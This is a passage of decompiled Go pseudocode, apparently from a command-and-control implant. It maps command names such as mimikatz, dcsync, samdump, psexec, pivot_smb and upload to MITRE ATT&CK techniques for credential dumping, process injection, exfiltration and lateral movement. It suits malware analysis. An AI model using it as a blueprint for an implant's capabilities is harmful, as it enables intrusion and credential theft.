  v203[1] = (`interface {}` *)&unk_1;
  v203[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v205 = runtime.gcWriteBarrier2();
    v204 = (`interface {}` *)v698;
    *v205 = v698;
    v205[1] = *v203;
  }
  else
  {
    v204 = (`interface {}` *)v698;
  }
  *v203 = v204;
  memset(&v826.Technique, 0, sizeof(v826.Technique));
  v826.Tactic = sExecutionTa000;
  v898 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v898)[0].len = 52;
  (*v898)[0].str = (uint8 *)"Command and Scripting Interpreter (T1059 - 001, 003)";
  v826.Technique.array = (string *)v898;
  v826.Technique.len = 1;
  v826.Technique.cap = 1;
  v848 = v826;
  memset(&v825.Technique, 0, sizeof(v825.Technique));
  v825.Tactic = sPrivilegeEscal;
  v899 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v899)[0].len = 49;
  (*v899)[0].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 002, 003)";
  v825.Technique.array = (string *)v899;
  v825.Technique.len = 1;
  v825.Technique.cap = 1;
  v808 = v825;
  v697 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v206 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v207 = (`interface {}` *)v697;
  (*v697)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v208 = runtime.gcWriteBarrier2();
    *v208 = (void *)v206;
    v208[1] = v207->data;
  }
  v207->data = (void *)v206;
  v209 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v210 = (`interface {}` *)v697;
  (*v697)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v211 = runtime.gcWriteBarrier2();
    *v211 = (void *)v209;
    v211[1] = v210[1].data;
  }
  v210[1].data = (void *)v209;
  v212 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "system_exec", 11);
  v212[1] = (`interface {}` *)&unk_2;
  v212[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v214 = runtime.gcWriteBarrier2();
    v213 = (`interface {}` *)v697;
    *v214 = v697;
    v214[1] = *v212;
  }
  else
  {
    v213 = (`interface {}` *)v697;
  }
  *v212 = v213;
  memset(&v824.Technique, 0, sizeof(v824.Technique));
  v824.Tactic = sDefenseEvasion;
  v900 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v900)[0].len = 36;
  (*v900)[0].str = (uint8 *)"Process Injection (T1055 - 001, 002)";
  v824.Technique.array = (string *)v900;
  v824.Technique.len = 1;
  v824.Technique.cap = 1;
  v808 = v824;
  v696 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v215 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v216 = (`interface {}` *)v696;
  (*v696)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v217 = runtime.gcWriteBarrier2();
    *v217 = (void *)v215;
    v217[1] = v216->data;
  }
  v216->data = (void *)v215;
  v218 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "loadr", 5);
  v218[1] = (`interface {}` *)&unk_1;
  v218[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v220 = runtime.gcWriteBarrier2();
    v219 = (`interface {}` *)v696;
    *v220 = v696;
    v220[1] = *v218;
  }
  else
  {
    v219 = (`interface {}` *)v696;
  }
  *v218 = v219;
  memset(&v823.Technique, 0, sizeof(v823.Technique));
  v823.Tactic = sCommandAndCont;
  v901 = (`[4]string` *)runtime.newobject(&`RTYPE_[4]string`);
  (*v901)[0].len = 40;
  (*v901)[0].str = (uint8 *)"Application Layer Protocol (T1071 - 001)";
  (*v901)[1].len = 27;
  (*v901)[1].str = (uint8 *)"Data Encoding (T1132 - 002)";
  (*v901)[2].len = 30;
  (*v901)[2].str = (uint8 *)"Data Obfuscation (T1001 - 001)";
  (*v901)[3].len = 25;
  (*v901)[3].str = (uint8 *)"Encrypted Channel (T1573)";
  v823.Technique.array = (string *)v901;
  v823.Technique.len = 4;
  v823.Technique.cap = 4;
  v808 = v823;
  memset(&v822.Technique, 0, sizeof(v822.Technique));
  v822.Tactic = sExfiltrationTa;
  v902 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v902)[0].len = 33;
  (*v902)[0].str = (uint8 *)"Data Transfer Size Limits (T1030)";
  (*v902)[1].len = 36;
  (*v902)[1].str = (uint8 *)"Exfiltration Over C2 Channel (T1041)";
  v822.Technique.array = (string *)v902;
  v822.Technique.len = 2;
  v822.Technique.cap = 2;
  v848 = v822;
  v695 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v221 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v222 = (`interface {}` *)v695;
  (*v695)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v223 = runtime.gcWriteBarrier2();
    *v223 = (void *)v221;
    v223[1] = v222->data;
  }
  v222->data = (void *)v221;
  v224 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v225 = (`interface {}` *)v695;
  (*v695)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v226 = runtime.gcWriteBarrier2();
    *v226 = (void *)v224;
    v226[1] = v225[1].data;
  }
  v225[1].data = (void *)v224;
  v227 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "download", 8);
  v227[1] = (`interface {}` *)&unk_2;
  v227[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v229 = runtime.gcWriteBarrier2();
    v228 = (`interface {}` *)v695;
    *v229 = v695;
    v229[1] = *v227;
  }
  else
  {
    v228 = (`interface {}` *)v695;
  }
  *v227 = v228;
  memset(&v821.Technique, 0, sizeof(v821.Technique));
  v821.Tactic = sCollectionTa00;
  v903 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v903)[0].len = 22;
  (*v903)[0].str = (uint8 *)"Screen Capture (T1113)";
  v821.Technique.array = (string *)v903;
  v821.Technique.len = 1;
  v821.Technique.cap = 1;
  v848 = v821;
  v694 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v230 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v231 = (`interface {}` *)v694;
  (*v694)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v232 = runtime.gcWriteBarrier2();
    *v232 = (void *)v230;
    v232[1] = v231->data;
  }
  v231->data = (void *)v230;
  v233 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "screenshot", 10);
  v233[1] = (`interface {}` *)&unk_1;
  v233[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v235 = runtime.gcWriteBarrier2();
    v234 = (`interface {}` *)v694;
    *v235 = v694;
    v235[1] = *v233;
  }
  else
  {
    v234 = (`interface {}` *)v694;
  }
  *v233 = v234;
  memset(&v819.Technique, 0, sizeof(v819.Technique));
  v819.Tactic = sDiscoveryTa000;
  v904 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v904)[0].len = 22;
  (*v904)[0].str = (uint8 *)"Query Registry (T1012)";
  v819.Technique.array = (string *)v904;
  v819.Technique.len = 1;
  v819.Technique.cap = 1;
  v848 = v819;
  v693 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v236 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v237 = (`interface {}` *)v693;
  (*v693)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v238 = runtime.gcWriteBarrier2();
    *v238 = (void *)v236;
    v238[1] = v237->data;
  }
  v237->data = (void *)v236;
  v239 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C1AA, 3);
  v239[1] = (`interface {}` *)&unk_1;
  v239[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v241 = runtime.gcWriteBarrier2();
    v240 = (`interface {}` *)v693;
    *v241 = v693;
    v241[1] = *v239;
  }
  else
  {
    v240 = (`interface {}` *)v693;
  }
  *v239 = v240;
  memset(&v818.Technique, 0, sizeof(v818.Technique));
  v818.Tactic = sDefenseEvasion;
  v905 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v905)[0].len = 36;
  (*v905)[0].str = (uint8 *)"Process Injection (T1055 - 001, 002)";
  v818.Technique.array = (string *)v905;
  v818.Technique.len = 1;
  v818.Technique.cap = 1;
  v848 = v818;
  v692 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v242 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v243 = (`interface {}` *)v692;
  (*v692)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v244 = runtime.gcWriteBarrier2();
    *v244 = (void *)v242;
    v244[1] = v243->data;
  }
  v243->data = (void *)v242;
  v245 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "set_child", 9);
  v245[1] = (`interface {}` *)&unk_1;
  v245[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v247 = runtime.gcWriteBarrier2();
    v246 = (`interface {}` *)v692;
    *v247 = v692;
    v247[1] = *v245;
  }
  else
  {
    v246 = (`interface {}` *)v692;
  }
  *v245 = v246;
  memset(&v817.Technique, 0, sizeof(v817.Technique));
  v817.Tactic = sDiscoveryTa000;
  v906 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v906)[0].len = 32;
  (*v906)[0].str = (uint8 *)"System Service Discovery (T1007)";
  v817.Technique.array = (string *)v906;
  v817.Technique.len = 1;
  v817.Technique.cap = 1;
  v848 = v817;
  v691 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v248 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v249 = (`interface {}` *)v691;
  (*v691)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v250 = runtime.gcWriteBarrier2();
    *v250 = (void *)v248;
    v250[1] = v249->data;
  }
  v249->data = (void *)v248;
  v251 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "scquery", 7);
  v251[1] = (`interface {}` *)&unk_1;
  v251[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v253 = runtime.gcWriteBarrier2();
    v252 = (`interface {}` *)v691;
    *v253 = v691;
    v253[1] = *v251;
  }
  else
  {
    v252 = (`interface {}` *)v691;
  }
  *v251 = v252;
  memset(&v816.Technique, 0, sizeof(v816.Technique));
  v816.Tactic = sDefenseEvasion;
  v907 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v907)[0].len = 31;
  (*v907)[0].str = (uint8 *)"Process Injection (T1055 - 001)";
  v816.Technique.array = (string *)v907;
  v816.Technique.len = 1;
  v816.Technique.cap = 1;
  v848 = v816;
  memset(&v815.Technique, 0, sizeof(v815.Technique));
  v815.Tactic = sExecutionTa000;
  v908 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v908)[0].len = 46;
  (*v908)[0].str = (uint8 *)"Command and Scripting Interpreter (1059 - 001)";
  v815.Technique.array = (string *)v908;
  v815.Technique.len = 1;
  v815.Technique.cap = 1;
  v808 = v815;
  v690 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v254 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v255 = (`interface {}` *)v690;
  (*v690)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v256 = runtime.gcWriteBarrier2();
    *v256 = (void *)v254;
    v256[1] = v255->data;
  }
  v255->data = (void *)v254;
  v257 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v258 = (`interface {}` *)v690;
  (*v690)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v259 = runtime.gcWriteBarrier2();
    *v259 = (void *)v257;
    v259[1] = v258[1].data;
  }
  v258[1].data = (void *)v257;
  v260 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "psreflect", 9);
  v260[1] = (`interface {}` *)&unk_2;
  v260[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v262 = runtime.gcWriteBarrier2();
    v261 = (`interface {}` *)v690;
    *v262 = v690;
    v262[1] = *v260;
  }
  else
  {
    v261 = (`interface {}` *)v690;
  }
  *v260 = v261;
  memset(&v814.Technique, 0, sizeof(v814.Technique));
  v814.Tactic = sCredentialAcce;
  v909 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v909)[0].len = 35;
  (*v909)[0].str = (uint8 *)"OS Credential Dumping (T1003 - 006)";
  v814.Technique.array = (string *)v909;
  v814.Technique.len = 1;
  v814.Technique.cap = 1;
  v808 = v814;
  v689 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v263 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v264 = (`interface {}` *)v689;
  (*v689)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v265 = runtime.gcWriteBarrier2();
    *v265 = (void *)v263;
    v265[1] = v264->data;
  }
  v264->data = (void *)v263;
  v266 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "dcsync", 6);
  v266[1] = (`interface {}` *)&unk_1;
  v266[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v268 = runtime.gcWriteBarrier2();
    v267 = (`interface {}` *)v689;
    *v268 = v689;
    v268[1] = *v266;
  }
  else
  {
    v267 = (`interface {}` *)v689;
  }
  *v266 = v267;
  memset(&v813.Technique, 0, sizeof(v813.Technique));
  v813.Tactic = sDefenseEvasion;
  v910 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v910)[0].len = 36;
  (*v910)[0].str = (uint8 *)"Process Injection (T1055 - 001, 002)";
  v813.Technique.array = (string *)v910;
  v813.Technique.len = 1;
  v813.Technique.cap = 1;
  v808 = v813;
  memset(&v812.Technique, 0, sizeof(v812.Technique));
  v812.Tactic = sCredentialAcce;
  v911 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v911)[0].len = 35;
  (*v911)[0].str = (uint8 *)"OS Credential Dumping (T1003 - 006)";
  v812.Technique.array = (string *)v911;
  v812.Technique.len = 1;
  v812.Technique.cap = 1;
  v848 = v812;
  v688 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v269 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v270 = (`interface {}` *)v688;
  (*v688)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v271 = runtime.gcWriteBarrier2();
    *v271 = (void *)v269;
    v271[1] = v270->data;
  }
  v270->data = (void *)v269;
  v272 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v273 = (`interface {}` *)v688;
  (*v688)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v274 = runtime.gcWriteBarrier2();
    *v274 = (void *)v272;
    v274[1] = v273[1].data;
  }
  v273[1].data = (void *)v272;
  v275 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "mimikatz", 8);
  v275[1] = (`interface {}` *)&unk_2;
  v275[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v277 = runtime.gcWriteBarrier2();
    v276 = (`interface {}` *)v688;
    *v277 = v688;
    v277[1] = *v275;
  }
  else
  {
    v276 = (`interface {}` *)v688;
  }
  *v275 = v276;
  memset(&v811.Technique, 0, sizeof(v811.Technique));
  v811.Tactic = sDefenseEvasion;
  v912 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v912)[0].len = 36;
  (*v912)[0].str = (uint8 *)"Process Injection (T1055 - 001, 002)";
  v811.Technique.array = (string *)v912;
  v811.Technique.len = 1;
  v811.Technique.cap = 1;
  v848 = v811;
  memset(&v810.Technique, 0, sizeof(v810.Technique));
  v810.Tactic = sCredentialAcce;
  v913 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v913)[0].len = 35;
  (*v913)[0].str = (uint8 *)"OS Credential Dumping (T1003 - 002)";
  v810.Technique.array = (string *)v913;
  v810.Technique.len = 1;
  v810.Technique.cap = 1;
  v808 = v810;
  v687 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v278 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v279 = (`interface {}` *)v687;
  (*v687)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v280 = runtime.gcWriteBarrier2();
    *v280 = (void *)v278;
    v280[1] = v279->data;
  }
  v279->data = (void *)v278;
  v281 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v282 = (`interface {}` *)v687;
  (*v687)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v283 = runtime.gcWriteBarrier2();
    *v283 = (void *)v281;
    v283[1] = v282[1].data;
  }
  v282[1].data = (void *)v281;
  v284 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "samdump", 7);
  v284[1] = (`interface {}` *)&unk_2;
  v284[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v286 = runtime.gcWriteBarrier2();
    v285 = (`interface {}` *)v687;
    *v286 = v687;
    v286[1] = *v284;
  }
  else
  {
    v285 = (`interface {}` *)v687;
  }
  *v284 = v285;
  memset(&v809.Technique, 0, sizeof(v809.Technique));
  v809.Tactic = sDefenseEvasion;
  v914 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v914)[0].len = 31;
  (*v914)[0].str = (uint8 *)"Process Injection (T1055 - 002)";
  v809.Technique.array = (string *)v914;
  v809.Technique.len = 1;
  v809.Technique.cap = 1;
  v808 = v809;
  memset(&v806.Technique, 0, sizeof(v806.Technique));
  v806.Tactic = sExecutionTa000;
  v915 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v915)[0].len = 46;
  (*v915)[0].str = (uint8 *)"Command and Scripting Interpreter (1059 - 001)";
  v806.Technique.array = (string *)v915;
  v806.Technique.len = 1;
  v806.Technique.cap = 1;
  v848 = v806;
  v686 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v287 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v288 = (`interface {}` *)v686;
  (*v686)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v289 = runtime.gcWriteBarrier2();
    *v289 = (void *)v287;
    v289[1] = v288->data;
  }
  v288->data = (void *)v287;
  v290 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v291 = (`interface {}` *)v686;
  (*v686)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v292 = runtime.gcWriteBarrier2();
    *v292 = (void *)v290;
    v292[1] = v291[1].data;
  }
  v291[1].data = (void *)v290;
  v293 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "sharpreflect", 12);
  v293[1] = (`interface {}` *)&unk_2;
  v293[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v295 = runtime.gcWriteBarrier2();
    v294 = (`interface {}` *)v686;
    *v295 = v686;
    v295[1] = *v293;
  }
  else
  {
    v294 = (`interface {}` *)v686;
  }
  *v293 = v294;
  memset(&v805.Technique, 0, sizeof(v805.Technique));
  v805.Tactic = sCommandAndCont;
  v916 = (`[4]string` *)runtime.newobject(&`RTYPE_[4]string`);
  (*v916)[0].len = 40;
  (*v916)[0].str = (uint8 *)"Application Layer Protocol (T1071 - 001)";
  (*v916)[1].len = 27;
  (*v916)[1].str = (uint8 *)"Data Encoding (T1132 - 002)";
  (*v916)[2].len = 30;
  (*v916)[2].str = (uint8 *)"Data Obfuscation (T1001 - 001)";
  (*v916)[3].len = 25;
  (*v916)[3].str = (uint8 *)"Encrypted Channel (T1573)";
  v805.Technique.array = (string *)v916;
  v805.Technique.len = 4;
  v805.Technique.cap = 4;
  v848 = v805;
  v685 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v296 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v297 = (`interface {}` *)v685;
  (*v685)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v298 = runtime.gcWriteBarrier2();
    *v298 = (void *)v296;
    v298[1] = v297->data;
  }
  v297->data = (void *)v296;
  v299 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "upload", 6);
  v299[1] = (`interface {}` *)&unk_1;
  v299[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v301 = runtime.gcWriteBarrier2();
    v300 = (`interface {}` *)v685;
    *v301 = v685;
    v301[1] = *v299;
  }
  else
  {
    v300 = (`interface {}` *)v685;
  }
  *v299 = v300;
  memset(&v804.Technique, 0, sizeof(v804.Technique));
  v804.Tactic = sCommandAndCont;
  v917 = (`[3]string` *)runtime.newobject(&`RTYPE_[3]string`);
  (*v917)[0].len = 27;
  (*v917)[0].str = (uint8 *)"Data Encoding (T1132 - 002)";
  (*v917)[1].len = 25;
  (*v917)[1].str = (uint8 *)"Encrypted Channel (T1573)";
  (*v917)[2].len = 25;
  (*v917)[2].str = (uint8 *)"Non-Standard Port (T1571)";
  v804.Technique.array = (string *)v917;
  v804.Technique.len = 3;
  v804.Technique.cap = 3;
  v848 = v804;
  memset(&v803.Technique, 0, sizeof(v803.Technique));
  v803.Tactic = sLateralMovemen;
  v918 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v918)[0].len = 29;
  (*v918)[0].str = (uint8 *)"Lateral Tool Transfer (T1570)";
  (*v918)[1].len = 29;
  (*v918)[1].str = (uint8 *)"Remote Services (T1021 - 002)";
  v803.Technique.array = (string *)v918;
  v803.Technique.len = 2;
  v803.Technique.cap = 2;
  v808 = v803;
  v684 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v302 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v303 = (`interface {}` *)v684;
  (*v684)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v304 = runtime.gcWriteBarrier2();
    *v304 = (void *)v302;
    v304[1] = v303->data;
  }
  v303->data = (void *)v302;
  v305 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v306 = (`interface {}` *)v684;
  (*v684)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v307 = runtime.gcWriteBarrier2();
    *v307 = (void *)v305;
    v307[1] = v306[1].data;
  }
  v306[1].data = (void *)v305;
  v308 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "pivot_tcp", 9);
  v308[1] = (`interface {}` *)&unk_2;
  v308[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v310 = runtime.gcWriteBarrier2();
    v309 = (`interface {}` *)v684;
    *v310 = v684;
    v310[1] = *v308;
  }
  else
  {
    v309 = (`interface {}` *)v684;
  }
  *v308 = v309;
  memset(&v802.Technique, 0, sizeof(v802.Technique));
  v802.Tactic = sDefenseEvasion;
  v919 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v919)[0].len = 26;
  (*v919)[0].str = (uint8 *)"Masquerading (T1036 - 004)";
  v802.Technique.array = (string *)v919;
  v802.Technique.len = 1;
  v802.Technique.cap = 1;
  v808 = v802;
  v683 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v311 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v312 = (`interface {}` *)v683;
  (*v683)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v313 = runtime.gcWriteBarrier2();
    *v313 = (void *)v311;
    v313[1] = v312->data;
  }
  v312->data = (void *)v311;
  v314 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "set_argument", 12);
  v314[1] = (`interface {}` *)&unk_1;
  v314[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v316 = runtime.gcWriteBarrier2();
    v315 = (`interface {}` *)v683;
    *v316 = v683;
    v316[1] = *v314;
  }
  else
  {
    v315 = (`interface {}` *)v683;
  }
  *v314 = v315;
  memset(&v801.Technique, 0, sizeof(v801.Technique));
  v801.Tactic = sCommandAndCont;
  v920 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v920)[0].len = 40;
  (*v920)[0].str = (uint8 *)"Application Layer Protocol (T1071 - 001)";
  (*v920)[1].len = 25;
  (*v920)[1].str = (uint8 *)"Encrypted Channel (T1573)";
  v801.Technique.array = (string *)v920;
  v801.Technique.len = 2;
  v801.Technique.cap = 2;
  v808 = v801;
  memset(&v800.Technique, 0, sizeof(v800.Technique));
  v800.Tactic = sLateralMovemen;
  v921 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v921)[0].len = 29;
  (*v921)[0].str = (uint8 *)"Lateral Tool Transfer (T1570)";
  (*v921)[1].len = 29;
  (*v921)[1].str = (uint8 *)"Remote Services (T1021 - 002)";
  v800.Technique.array = (string *)v921;
  v800.Technique.len = 2;
  v800.Technique.cap = 2;
  v848 = v800;
  v682 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v317 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v318 = (`interface {}` *)v682;
  (*v682)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v319 = runtime.gcWriteBarrier2();
    *v319 = (void *)v317;
    v319[1] = v318->data;
  }
  v318->data = (void *)v317;
  v320 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v321 = (`interface {}` *)v682;
  (*v682)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v322 = runtime.gcWriteBarrier2();
    *v322 = (void *)v320;
    v322[1] = v321[1].data;
  }
  v321[1].data = (void *)v320;
  v323 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "pivot_smb", 9);
  v323[1] = (`interface {}` *)&unk_2;
  v323[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v325 = runtime.gcWriteBarrier2();
    v324 = (`interface {}` *)v682;
    *v325 = v682;
    v325[1] = *v323;
  }
  else
  {
    v324 = (`interface {}` *)v682;
  }
  *v323 = v324;
  memset(&v799.Technique, 0, sizeof(v799.Technique));
  v799.Tactic = sExecutionTa000;
  v922 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v922)[0].len = 31;
  (*v922)[0].str = (uint8 *)"Process Injection (T1055 - 002)";
  (*v922)[1].len = 48;
  (*v922)[1].str = (uint8 *)"System Services: Service Execution (T1569 - 002)";
  v799.Technique.array = (string *)v922;
  v799.Technique.len = 2;
  v799.Technique.cap = 2;
  v848 = v799;
  memset(&v798.Technique, 0, sizeof(v798.Technique));
  v798.Tactic = sDefenseEvasion;
  v923 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v923)[0].len = 62;
  (*v923)[0].str = (uint8 *)"Create or Modify System Process: Windows Service (T1543 - 003)";
  v798.Technique.array = (string *)v923;
  v798.Technique.len = 1;
  v798.Technique.cap = 1;
  v808 = v798;
  v681 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v326 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v327 = (`interface {}` *)v681;
  (*v681)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v328 = runtime.gcWriteBarrier2();
    *v328 = (void *)v326;
    v328[1] = v327->data;
  }
  v327->data = (void *)v326;
  v329 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v330 = (`interface {}` *)v681;
  (*v681)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v331 = runtime.gcWriteBarrier2();
    *v331 = (void *)v329;
    v331[1] = v330[1].data;
  }
  v330[1].data = (void *)v329;
  v332 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "psexec", 6);
  v332[1] = (`interface {}` *)&unk_2;
  v332[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v334 = runtime.gcWriteBarrier2();
    v333 = (`interface {}` *)v681;
    *v334 = v681;
    v334[1] = *v332;
  }
  else
  {
    v333 = (`interface {}` *)v681;
  }
  *v332 = v333;
  memset(&v797.Technique, 0, sizeof(v797.Technique));
  v797.Tactic = sExecutionTa000;
  v924 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v924)[0].len = 48;
  (*v924)[0].str = (uint8 *)"System Services: Service Execution (T1569 - 002)";
  v797.Technique.array = (string *)v924;
  v797.Technique.len = 1;
